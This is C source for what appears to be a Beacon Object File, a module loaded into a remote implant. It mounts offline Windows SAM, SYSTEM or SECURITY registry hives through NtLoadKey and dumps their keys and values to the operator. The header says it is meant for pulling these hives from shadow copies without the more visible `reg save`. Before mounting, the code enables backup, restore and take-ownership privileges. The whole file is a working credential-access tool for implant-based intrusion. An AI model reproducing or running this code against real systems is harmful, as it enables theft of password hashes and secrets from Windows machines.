/*
 * bof-sam-ntload <hive-file> [mount-name] [subkey] [max-values]
 *
 * Load an offline hive with NtLoadKey instead of RegLoadKey.  NtLoadKey is
 * the native path used by the kernel and avoids the Win32 wrapper's
 * additional bookkeeping; the hive is mounted under
 *   \Registry\Machine\<mount-name>
 * and removed again before the BOF returns.
 *
 * Typical use is copying SAM/SYSTEM/SECURITY out of a shadow copy (or from
 * an acquired image) and reading them without `reg save` on the live system.
 * Requires SeRestorePrivilege/SeBackupPrivilege; run elevated.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "reghelp.h"

typedef struct {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR  Buffer;
} BOF_USTR;

typedef struct {
    ULONG Length;
    HANDLE RootDirectory;
    BOF_USTR *ObjectName;
    ULONG Attributes;
    PVOID SecurityDescriptor;
    PVOID SecurityQualityOfService;
} BOF_OA;

#define BOF_OBJ_CASE_INSENSITIVE 0x00000040UL

static void enable_priv(const char *name)
{
    HANDLE tok = NULL;
    TOKEN_PRIVILEGES tp;
    LUID luid;

    if (!ADVAPI32$OpenProcessToken(KERNEL32$GetCurrentProcess(),
                                   TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &tok))
        return;
    if (ADVAPI32$LookupPrivilegeValueA(NULL, name, &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        ADVAPI32$AdjustTokenPrivileges(tok, FALSE, &tp, sizeof(tp), NULL, NULL);
    }
    KERNEL32$CloseHandle(tok);
}

static void make_ustr(BOF_USTR *u, wchar_t *buf)
{
    u->Buffer = buf;
    u->Length = (USHORT)(bof_wcslen(buf) * 2);
    u->MaximumLength = (USHORT)((bof_wcslen(buf) + 1) * 2);
}

void go(char *args, int alen)
{
    datap parser;
    char *hive = "", *mount = "", *subkey = "", *mp = "";
    int hlen = 0, mlen = 0, slen = 0, plen = 0;
    int maxv = 200;
    wchar_t whive[1024], wtarget[512];
    BOF_USTR ufile, utarget;
    BOF_OA oa_target;
    NTSTATUS st;
    char keypath[600];

    BeaconDataParse(&parser, args, alen);
    hive = BeaconDataExtract(&parser, &hlen);
    mount = BeaconDataExtract(&parser, &mlen);
    subkey = BeaconDataExtract(&parser, &slen);
    mp = BeaconDataExtract(&parser, &plen);
    if (!hive || !hive[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: sam-ntload <hive-file> [mount-name] [subkey] [max-values]\n");
        return;
    }
    if (!mount || !mount[0]) mount = "BOF_NTLOAD";
    if (!subkey) subkey = "";
    if (mp && mp[0]) maxv = bof_atoi(mp);
    if (maxv <= 0 || maxv > 2000) maxv = 200;

    enable_priv("SeRestorePrivilege");
    enable_priv("SeBackupPrivilege");
    enable_priv("SeTakeOwnershipPrivilege");

    if (bof_a2w(hive, whive, 1024) <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "hive path is empty or too long\n");
        return;
    }
    {
        char target[512];
        bof_snprintf(target, sizeof(target), "\\Registry\\Machine\\%s", mount);
        if (bof_a2w(target, wtarget, 512) <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "mount name is too long\n");
            return;
        }
    }

    make_ustr(&ufile, whive);
    make_ustr(&utarget, wtarget);
    bof_memzero(&oa_target, sizeof(oa_target));
    oa_target.Length = sizeof(oa_target);
    oa_target.ObjectName = &utarget;
    oa_target.Attributes = BOF_OBJ_CASE_INSENSITIVE;

    BeaconPrintf(CALLBACK_OUTPUT,
                 "================ NtLoadKey hive mount ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] file : %s\n", hive);
    BeaconPrintf(CALLBACK_OUTPUT, "[*] mount: HKLM\\%s\n", mount);

    st = NTDLL$NtLoadKey(&oa_target, &ufile);
    if (st < 0) {
        bof_error_ntstatus("NtLoadKey", st,
                           "requires SeRestorePrivilege and an unlocked hive file");
        bof_error_context("file", hive);
        return;
    }
    BeaconPrintf(CALLBACK_OUTPUT, "[+] hive mounted at HKLM\\%s\n", mount);

    if (subkey[0])
        bof_snprintf(keypath, sizeof(keypath), "%s\\%s", mount, subkey);
    else
        bof_strncpy(keypath, mount, sizeof(keypath));

    bof_reg_list_subkeys(HKEY_LOCAL_MACHINE, keypath, 500, 0);
    bof_reg_dump_values(HKEY_LOCAL_MACHINE, keypath, maxv);

    /* Always unload, even when the dump failed. */
    st = NTDLL$NtUnloadKey(&oa_target);
    if (st < 0)
        bof_error_ntstatus("NtUnloadKey", st,
                           "the hive is still mounted; unload it manually");
    else
        BeaconPrintf(CALLBACK_OUTPUT, "[+] hive unloaded\n");

}
